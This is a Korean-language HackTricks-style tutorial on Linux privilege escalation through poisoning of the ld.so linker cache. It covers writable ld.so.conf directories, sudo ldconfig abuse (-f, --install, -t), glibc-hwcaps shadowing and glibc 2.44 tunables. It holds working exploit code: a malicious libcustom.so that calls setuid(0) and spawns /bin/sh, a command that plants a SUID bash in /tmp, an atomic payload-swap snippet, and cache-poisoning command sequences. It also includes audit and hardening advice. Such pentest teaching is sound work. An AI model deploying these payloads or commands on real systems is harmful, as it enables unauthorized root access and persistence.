# <span class="translation-source-anchor" id="ldso-privesc-exploit-example"></span>ld.so 프리브에스컬레이션 익스플로잇 예제

{{#include ../../banners/hacktricks-training.md}}

이 페이지는 **`/etc/ld.so.conf` 또는 `ldconfig`를 통해 시스템 링커 캐시를 오염시키는** 집중 실습입니다. 누락된 라이브러리 주입, 쓰기 가능한 `RPATH`/`RUNPATH`, `LD_PRELOAD` 및 그 밖의 일반적인 SUID 링커 악용은 [SUID 공유 라이브러리 및 링커 악용](suid-shared-library-and-linker-abuse.md)을 참조하세요.

## <span class="translation-source-anchor" id="prepare-the-environment"></span>환경 준비

다음 섹션에서 환경을 준비하는 데 사용할 파일의 코드를 확인할 수 있습니다.

{{#tabs}}
{{#tab name="sharedvuln.c"}}

```c
#include <stdio.h>
#include "libcustom.h"

int main(){
    printf("Welcome to my amazing application!\n");
    vuln_func();
    return 0;
}
```

{{#endtab}}

{{#tab name="libcustom.h"}}

```c
#include <stdio.h>

void vuln_func();
```

{{#endtab}}

{{#tab name="libcustom.c"}}

```c
#include <stdio.h>

void vuln_func()
{
    puts("Hi");
}
```

{{#endtab}}
{{#endtabs}}

1. 해당 파일을 같은 폴더에 만들어 **두세요** .
2. **라이브러리**를 **컴파일**합니다: `gcc -shared -o libcustom.so -fPIC libcustom.c`
3. `libcustom.so`를 `/usr/lib`에 **복사**하고 캐시를 새로 고칩니다: `sudo cp libcustom.so /usr/lib && sudo ldconfig` (루트 권한 필요)
4. **실행 파일**을 **컴파일**합니다: `gcc sharedvuln.c -o sharedvuln -lcustom`

### <span class="translation-source-anchor" id="check-the-environment"></span>환경 확인

_libcustom.so_ 가 _/usr/lib_ 에서 **로드**되고 바이너리를 **실행**할 수 있는지 확인하세요.

```
$ ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007ffc9a1f7000)
	libcustom.so => /usr/lib/libcustom.so (0x00007fb27ff4d000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007fb27fb83000)
	/lib64/ld-linux-x86-64.so.2 (0x00007fb28014f000)

$ ./sharedvuln
Welcome to my amazing application!
Hi
```

### <span class="translation-source-anchor" id="useful-triage-commands"></span>유용한 초기 분석 명령

실제 대상에 공격을 시도할 때는 바이너리에 필요한 **정확한 라이브러리 이름** , 로더가 **현재 확인하는 항목**, 그리고 실행 중인 캐시를 변경하지 않고 쓸 수 있는 설정 경로를 확인하세요.<sup>[[1]](#references)[[2]](#references)[[5]](#references)</sup>

```bash
# Needed SONAME and program interpreter
readelf -d ./sharedvuln | grep NEEDED
interp=$(readelf -l ./sharedvuln | sed -n 's/.*interpreter: \(.*\)]/\1/p')

# Cached candidates and the path selected by the loader
ldconfig -p | grep -F libcustom
"$interp" --list ./sharedvuln 2>/dev/null
"$interp" --inhibit-cache --list ./sharedvuln 2>/dev/null
LD_DEBUG=libs ./sharedvuln 2>&1 | grep -E 'find library|trying file'

# Configuration, writable config objects, and every component of a configured path
grep -RnsEv '^[[:space:]]*(#|$)' /etc/ld.so.conf /etc/ld.so.conf.d 2>/dev/null
find /etc/ld.so.conf /etc/ld.so.conf.d -writable -ls 2>/dev/null
namei -l /home/ubuntu/lib

# Enumerate what ldconfig would scan without changing links (-X) or the cache (-N)
/sbin/ldconfig -N -X -v 2>/dev/null
```

`ldd`는 **신뢰할 수 있는** 실행 파일에만 사용하세요. 일부 구현이나 특이한 ELF 인터프리터에서는 공격자가 제어하는 코드가 실행될 수 있습니다. `objdump -p ./file | grep NEEDED`를 사용하면 직접 의존성을 안전하게 나열할 수 있습니다. 신뢰할 수 있는 대상의 경우, 확인한 인터프리터를 `--list`와 함께 실행하면 실제 라이브러리 확인 결과를 볼 수 있습니다. 이 결과를 `--inhibit-cache --list` 실행 결과와 비교하세요. 결과가 다르면 일반 검색 경로 규칙이 아니라 `/etc/ld.so.cache`가 해당 객체를 선택했다는 뜻입니다.<sup>[[1]](#references)[[4]](#references)</sup>

알아두면 유용한 몇 가지 주의 사항:

- `sudo echo ... > /etc/ld.so.conf.d/x.conf`는 보통 **작동하지 않습니다** .
  리디렉션은 현재 셸에서 처리되기 때문입니다. 대신
  `echo "/home/ubuntu/lib" | sudo tee /etc/ld.so.conf.d/privesc.conf`를 사용하세요.
- **SUID/권한 상승** 바이너리는 **보안 실행 모드**로 실행됩니다. `LD_LIBRARY_PATH`
  는 무시되고, `LD_PRELOAD`에는 제한이 적용됩니다(슬래시가 포함된 이름은
  무시되며, 표준 디렉터리의 setuid 표시 라이브러리만
  미리 로드될 수 있습니다). 루트 사용자가 `ldconfig`를 실행하면 
  `/etc/ld.so.conf`에 나열된 디렉터리가 `/etc/ld.so.cache`에 포함될 수 있으므로, 이 잘못된 설정은
  여전히 권한이 높은 프로그램에 영향을 줄 수 있습니다.<sup>[[1]](#references)[[2]](#references)</sup>
- 보안 실행 모드에서는 `LD_DEBUG`도 무시됩니다(`/etc/suid-debug`가 존재하는 경우는 제외). 따라서 권한이 있는 실행에서 출력이 나오길 기대하기보다는, 동등한 비 SUID 실행에서 추적 정보를 수집하세요.<sup>[[1]](#references)</sup>
- glibc 2.33 이상에서는 동적 로더가 
  `--list-diagnostics`도 제공하며, 이를 통해 기계 판독이 가능한 로더 진단 정보와
  내장 검색 경로 정보를 출력할 수 있습니다. 하이재킹이 예상대로 작동하지 않을 때 유용합니다.<sup>[[1]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="cache-and-soname-constraints"></span>캐시 및 SONAME 제약

`ldconfig`는 설정된 디렉터리의 임의 파일을 모두 캐시에 넣지는 않습니다. ELF 헤더를 검사하고 `lib*.so*` 또는 `ld-*.so*`와 일치하는 이름을 찾으며, 일반적인 `libfoo.so -> libfoo.so.1 -> libfoo.so.1.12` 연결 구조를 기대합니다. 따라서 주입되는 객체는 대상 아키텍처/클래스와 정확히 일치하는 `DT_NEEDED` 이름(일반적으로 해당 객체의 `DT_SONAME`)을 가져야 하며, 피해 프로세스가 확인하는 심볼/버전도 포함해야 합니다.<sup>[[2]](#references)</sup>

```bash
readelf -h /home/ubuntu/lib/libcustom.so | grep -E 'Class:|Machine:'
readelf -d /home/ubuntu/lib/libcustom.so | grep SONAME
readelf -Ws /home/ubuntu/lib/libcustom.so | grep vuln_func
ldconfig -p | grep -F 'libcustom.so'
```

이 예시처럼 대상 전용 라이브러리를 사용하는 것이 좋습니다. 불완전한 객체로 일반적인 SONAME을 가로채면, 의도한 권한 대상 프로세스가 실행되기도 전에 해당 객체를 확인하는 모든 프로세스가 중단될 수 있습니다.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="cached-path-persistence-and-atomic-swaps"></span>캐시된 경로의 지속성과 원자적 교체

캐시에는 **라이브러리 이름과 경로명**의 매핑이 기록되며, 공유 객체 자체가 포함되는 것은 아닙니다. 공격자가 제어하는 경로명이 캐시에 기록된 뒤에는, 해당 정확한 경로의 객체를 교체하면 `ldconfig`를 다시 실행하지 않아도 새로 시작되는 프로세스에 영향을 줍니다. 이를 통해 유용한 검사 시점과 사용 시점의 경쟁 패턴을 만들 수 있습니다. 관리자가 캐시를 다시 빌드하거나 점검하는 동안 유효한 라이브러리를 노출한 다음, 페이로드를 해당 파일 위에 원자적으로 이름 변경해 덮어씁니다. 이미 실행 중인 프로세스는 기존에 매핑한 객체를 계속 사용합니다.<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

```bash
cache_path=$("$interp" --list ./sharedvuln | awk '/libcustom\.so/{print $3; exit}')
cp ./payload.so "${cache_path}.new"
mv -f "${cache_path}.new" "$cache_path"
```

마찬가지로 `ld.so.conf`에서 악성 행을 삭제해도 이미 기록된 항목이 저절로 제거되지는 않습니다. 관리자는 신뢰할 수 없는 객체를 제거하고, 소유권/쓰기 권한을 바로잡은 다음 캐시를 다시 빌드해야 합니다. 위의 `--inhibit-cache` 비교를 사용하면 오래된 캐시 항목과 여전히 활성화된 설정 경로를 구분할 수 있습니다.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="exploit"></span>익스플로잇

이 시나리오에서 관리자가 취약한 항목을 `/etc/ld.so.conf.d/` 아래의
파일에 추가했으며, 이 파일이 시스템의
`/etc/ld.so.conf`에 포함된다고 가정해 보겠습니다.<sup>[[1]](#references)[[2]](#references)</sup>

```bash
echo "/home/ubuntu/lib" | sudo tee /etc/ld.so.conf.d/privesc.conf
```

취약한 폴더는 _/home/ubuntu/lib_ 입니다(이 경로에는 쓰기 권한이 있습니다).\
**다운로드 및 컴파일**을 해당 경로에서 수행합니다:

```c
// gcc -shared -fPIC -Wl,-soname,libcustom.so -o libcustom.so libcustom.c

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/types.h>

void vuln_func(void){
    setgid(0);
    setuid(0);
    puts("I'm the bad library");
    system("/bin/sh");
}
```

나중에 **root** (또는 다른 권한 있는 계정)가 취약한 바이너리를 실행할 것으로 예상된다면, 대화형 셸을 띄우는 대신 **root 소유의 파일**을 남기는 편이 보통 더 낫습니다. 예를 들면 다음과 같습니다:

```c
system("cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash");
```

그런 다음 권한이 있는 실행이 이루어진 후 `/tmp/rootbash -p`를 사용할 수 있습니다.

잘못 설정된 경로 안에 **악성 libcustom 라이브러리를 만들었으므로** , 권한 상승에 성공한 **`ldconfig`** 실행을 통해 기본 캐시를 다시 빌드해야 합니다. 로컬 부팅 프로세스에서 실제로 이를 호출하는 경우에만 재부팅이 도움이 됩니다. 그렇지 않으면 관리자의 조치를 기다리거나, 사용 가능한 경우 안전하지 않은 sudo 규칙을 이용하세요.<sup>[[2]](#references)</sup>

이 작업이 끝나면 **다시 확인하여** `sharedvuln` 실행 파일이 `libcustom.so` 라이브러리를 어느 위치에서 로드하는지 확인합니다:

```c
$ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007ffeee766000)
	libcustom.so => /home/ubuntu/lib/libcustom.so (0x00007f3f27c1a000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007f3f27850000)
	/lib64/ld-linux-x86-64.so.2 (0x00007f3f27e1c000)
```

보시는 것처럼 **`/home/ubuntu/lib`에서 로드하고** , 사용자가 이를 실행하면 셸이 실행됩니다:

```c
$ ./sharedvuln
Welcome to my amazing application!
I'm the bad library
$ whoami
ubuntu
```

> [!TIP]
> 이 예시에서는 권한을 상승시키지 않았습니다. 하지만 실행되는 명령을 수정하고 **root 또는 다른 권한 있는 사용자가 취약한 바이너리를 실행할 때까지 기다리면** 권한을 상승시킬 수 있습니다.

### <span class="translation-source-anchor" id="modern-glibc-hwcaps-shadowing"></span>최신 `glibc-hwcaps` 섀도잉

glibc 2.33부터 로더는 `glibc-hwcaps/<level>/`의 **모든 라이브러리 검색 디렉터리** 아래에 있는 최적화 라이브러리를 우선적으로 선택할 수 있습니다. 따라서 `/home/ubuntu/lib`만 확인하는 것으로는 충분하지 않습니다. `/home/ubuntu/lib/glibc-hwcaps/x86-64-v3/`처럼 쓰기 가능하고 호환되는 하위 디렉터리에 `ldconfig`가 색인을 만든 뒤 기본 라이브러리를 가로채는 객체가 있을 수 있으며, 다른 CPU에서는 기본 객체를 계속 사용합니다. 이로 인해 아키텍처에 따라 선택적으로 하이재킹할 수도 있으며, 검증이 다른 CPU에서 이루어지면 이를 놓칠 수 있습니다.<sup>[[1]](#references)[[3]](#references)</sup>

```bash
# The loader prints the supported levels in priority order
"$interp" --help | sed -n '/Subdirectories of glibc-hwcaps/,$p'
find /home/ubuntu/lib/glibc-hwcaps -type d -writable -ls 2>/dev/null

# Example for a host that reports x86-64-v3 as supported
mkdir -p /home/ubuntu/lib/glibc-hwcaps/x86-64-v3
gcc -shared -fPIC -Wl,-soname,libcustom.so \
  -o /home/ubuntu/lib/glibc-hwcaps/x86-64-v3/libcustom.so libcustom.c
sudo ldconfig
ldconfig -p | grep -F libcustom.so
"$interp" --list ./sharedvuln | grep -F libcustom.so
```

현재 glibc 강화 지침에서는 중복 SONAME, 기본값이 아닌 검색 위치, `glibc-hwcaps` 하위 디렉터리의 객체를 피하도록 권고합니다. 감사할 때는 설정된 디렉터리와 상위 경로 구성 요소에 대해 소유권 및 쓰기 권한을 재귀적으로 점검하세요.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="other-misconfigurations---same-vuln"></span>기타 잘못된 설정 - 동일한 취약점

이전 예시에서는 관리자가 **설정 파일에서 `/etc/ld.so.conf.d/` 안에 권한이 없는 폴더를 지정한** 잘못된 구성을 가정했습니다.\
하지만 동일한 취약점을 유발할 수 있는 다른 잘못된 설정도 있습니다. 로드된 **설정 파일**에 **쓰기 권한**이 있거나, 쓰기 가능한 `/etc/ld.so.conf.d/` 디렉터리에 파일을 만들 수 있거나, `/etc/ld.so.conf`에 쓸 수 있다면 동일한 취약점을 설정하고 악용할 수 있습니다.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="exploit-2"></span>익스플로잇 2

**`ldconfig`에 대한 sudo 권한이 있다고 가정해 보겠습니다.** `ldconfig`는 위치 인수로 스캔할 디렉터리를 받으므로, 가장 간단한 캐시 포이즈닝 방식은 대개 다음과 같습니다.<sup>[[2]](#references)</sup>

```bash
sudo ldconfig /tmp
```

또는 `-f`를 사용하면 기본 캐시 출력 위치를 유지하면서 다른 설정 파일을 지정할 수 있습니다. 인수 필터가 위치 디렉터리는 차단하지만 `-f`는 허용하거나 여러 경로를 삽입해야 할 때 유용합니다.<sup>[[2]](#references)</sup>

```bash
cd /tmp
mkdir -p conf
echo "include /tmp/conf/*" > fake.ld.so.conf
echo "/tmp" > conf/evil.conf
```

이제 **앞선 익스플로잇**에서 설명한 대로 **악성 라이브러리를 `/tmp` 안에 만듭니다.**\
마지막으로 경로를 로드하고 바이너리가 라이브러리를 어디에서 불러오는지 확인해 보겠습니다.

```bash
# -f changes the input configuration; the default output is still /etc/ld.so.cache
sudo ldconfig -f fake.ld.so.conf

ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007fffa2dde000)
	libcustom.so => /tmp/libcustom.so (0x00007fcb07756000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007fcb0738c000)
	/lib64/ld-linux-x86-64.so.2 (0x00007fcb07958000)
```

**보시다시피 `ldconfig`에 대한 sudo 권한이 있으면 동일한 취약점을 악용할 수 있습니다.** 제한된 sudo 규칙을 평가할 때는 옵션의 세부 사항이 중요합니다. `-f`는 다른 설정을 선택하지만 `/etc/ld.so.cache`는 여전히 다시 생성합니다. `-C`는 캐시를 다른 위치로 지정하고, `-N`은 캐시 재생성을 막으며, `-X`는 링크 업데이트를 막지만 **`-N`과 함께 사용하지 않으면 캐시를 여전히 다시 생성합니다.** `-n`은 `-N`을 암시하므로 지정된 디렉터리의 링크는 업데이트할 수 있지만 캐시를 오염시킬 수는 없습니다. `-r`은 대체 루트 아래에서 작동하며 일반적으로 호스트 캐시를 변경하지 않습니다.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="glibc-244-installing-a-prebuilt-cache"></span>glibc 2.44: 사전 빌드된 캐시 설치

glibc 2.44에는 `ldconfig --install SOURCE`가 추가되었습니다. 이 옵션은 사전 빌드된 캐시를 선택한 캐시 대상 위치로 원자적으로 복사합니다. 다른 옵션으로 변경하지 않는 한 호스트의 `/etc/ld.so.cache`가 대상입니다(`-C` 또는 `-r`). 이로 인해 sudoers 규칙과 권한이 있는 래퍼에 또 다른 위험한 인수가 생깁니다. 공격자는 **권한 없이도** 유효한 캐시를 만든 다음, 허용된 `--install` 호출을 이용해 시스템 캐시를 교체할 수 있습니다. 설치 경로는 캐시 매직을 확인하지만 신뢰할 수 있는 설정으로 항목을 다시 생성하지는 않습니다.<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Build a valid cache as the unprivileged user. -X avoids changing symlinks.
/sbin/ldconfig -X -f /dev/null -t /dev/null \
  -C /tmp/evil.ld.so.cache /tmp
/sbin/ldconfig -p -C /tmp/evil.ld.so.cache | grep -F libcustom.so

# Dangerous when sudo permits ldconfig with attacker-selected arguments.
sudo /sbin/ldconfig --install /tmp/evil.ld.so.cache
"$interp" --list ./sharedvuln | grep -F libcustom.so
```

캐시에는 라이브러리의 바이트가 아니라 **경로명**이 여전히 들어 있으므로, 피해자가 시작될 때 `/tmp/libcustom.so`가 존재하고 호환되는 상태여야 합니다. 따라서 `-f`, 위치 디렉터리 또는 `-t`만 거부하는 필터는 glibc 2.44에서 불완전합니다. `--install`/`-I`도 거부하거나, 더 나은 방법으로 `ldconfig`를 아예 위임하지 마세요.<sup>[[9]](#references)[[10]](#references)</sup>

## <span class="translation-source-anchor" id="glibc-244-cached-system-wide-tunables"></span>glibc 2.44: 시스템 전체에 캐시되는 튜너블 설정

glibc 2.44부터 `ldconfig`는 `/etc/tunables.conf`도 파싱하고 해당 설정을 `/etc/ld.so.cache`의 확장 항목으로 저장합니다. 이 파일은 `include` 지시문과 프로세스별 필터를 지원합니다. 접두사는 적용 범위를 제어합니다. `@`/`onlysecure`는 `AT_SECURE` 프로세스에만 적용되고, `$`/`nonsecure`는 해당 프로세스를 제외하며, `*`/`anysecure`는 둘 모두에 적용됩니다. **접두사가 없는 항목은 기본적으로 비보안 프로세스에 적용됩니다.** 따라서 공격자는 setuid, setgid 또는 기능으로 권한이 상승된 프로그램에 영향을 주려면 명시적으로 `@` 또는 `*`를 사용해야 합니다. 이로 인해 감사 범위가 라이브러리 디렉터리를 넘어 확장됩니다. 쓰기 가능한 튜너블 설정 파일이나 포함된 파일은 권한이 있는 캐시를 다시 빌드한 뒤 실행되는 프로그램에 영향을 줄 수 있습니다.<sup>[[7]](#references)[[9]](#references)</sup>

같은 릴리스에는 `ldconfig -t TUNCONF`도 추가되었습니다. 이 옵션은 대체 튜너블 파일을 선택하면서 다른 옵션으로 변경하지 않는 한 일반 캐시에는 계속 기록합니다. 따라서 `-f`만 차단하려는 래퍼와 sudo 규칙은 `-t`, 임의의 위치 인수 디렉터리, `--install` 및 캐시 출력 조작도 거부해야 합니다.<sup>[[7]](#references)[[8]](#references)[[10]](#references)</sup>

```bash
# Detection / lab-only proof of cache influence
find /etc/tunables.conf -writable -ls 2>/dev/null
grep -nE '^[[:space:]]*include' /etc/tunables.conf 2>/dev/null
ldconfig --help | grep -E 'TUNCONF|tunables'
printf '*glibc.malloc.check=3\n' > /tmp/evil.tunconf
sudo ldconfig -t /tmp/evil.tunconf
"$interp" --list-tunables | grep -F glibc.malloc.check
sudo ldconfig                         # rebuild from the real configuration
```

### <span class="translation-source-anchor" id="target-selective-tunables"></span>대상별 튜너블

`[proc:PATTERN]` 필터는 실행 파일의 전체 `/proc/self/exe` 경로(`PATTERN`이 `/`로 시작하는 경우) 또는 기본 파일 이름이 일치할 때만 다음 항목을 적용합니다. 필터는 다음 필터, `[]`, 파일 끝 또는 포함 파일 경계에서 끝납니다. 따라서 변조된 캐시의 흔적을 줄일 수 있습니다. 변경된 동작을 하나의 권한 있는 피해 대상에만 제한할 수 있기 때문입니다.<sup>[[7]](#references)</sup>

```ini
# Affect only this AT_SECURE executable; "-" also forbids env overrides.
[proc:/usr/bin/passwd]
-@glibc.malloc.check=3
[]
```

`-`/`nonoverridable` 접두사는 `GLIBC_TUNABLES`가 캐시된 값을 덮어쓰지 못하게 합니다. `+`/`overridable`은 일반적인 덮어쓰기 동작을 복원합니다. 어차피 `AT_SECURE` 프로세스에서는 환경 변수가 완전히 무시됩니다. 파일 형식은 버전별로 달라질 수 있는 것으로 취급하세요. glibc 프로젝트는 이를 안정적인 인터페이스로 보장하지 않습니다. 특정 효과를 시도하기 전에 `"$interp" --list-tunables`로 지원되는 이름과 값을 확인하세요.<sup>[[7]](#references)[[9]](#references)</sup>

이것이 자동으로 임의 코드 실행을 뜻하는 것은 아닙니다. 이는 권한이 있는 **로더 동작 조작** 프리미티브입니다. glibc는 시스템 전체 값이 튜너블별 보안 검사를 거치지 않은 채 setuid/setgid 프로그램에 보안에 민감한 튜너블을 적용할 수 있다고 명시적으로 경고합니다. 범용 페이로드를 가정하기보다 대상별 메모리 할당기 변경, CPU 보안 강화 설정 변경 또는 서비스 거부 조건을 살펴보세요.<sup>[[7]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [ld.so(8) - Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [2] [ldconfig(8) - Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man8/ldconfig.8.html)
- [3] [동적 링커 강화 - GNU C 라이브러리](https://sourceware.org/glibc/manual/latest/html_node/Dynamic-Linker-Hardening.html)
- [4] [ldd(1) - Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man1/ldd.1.html)
- [5] [readelf (GNU 바이너리 유틸리티)](https://www.sourceware.org/binutils/docs/binutils/readelf.html)
- [6] [동적 링커 진단 (GNU C 라이브러리)](https://sourceware.org/glibc/manual/latest/html_node/Dynamic-Linker-Diagnostics.html)
- [7] [시스템 전체 튜너블 (GNU C 라이브러리 2.44)](https://sourceware.org/glibc/manual/2.44/html_node/System_002dwide-Tunables.html)
- [8] [시스템 전체 튜너블 추가: ldconfig 부분 (패치 v6 1/4)](https://sourceware.org/pipermail/libc-alpha/2026-March/175984.html)
- [9] [GNU C 라이브러리 버전 2.44 출시](https://sourceware.org/pipermail/libc-alpha/2026-July/179159.html)
- [10] [glibc 2.44 ldconfig 소스 코드](https://sourceware.org/git/?p=glibc.git;a=blob;f=elf/ldconfig.c;hb=glibc-2.44)
{{#include ../../banners/hacktricks-training.md}}
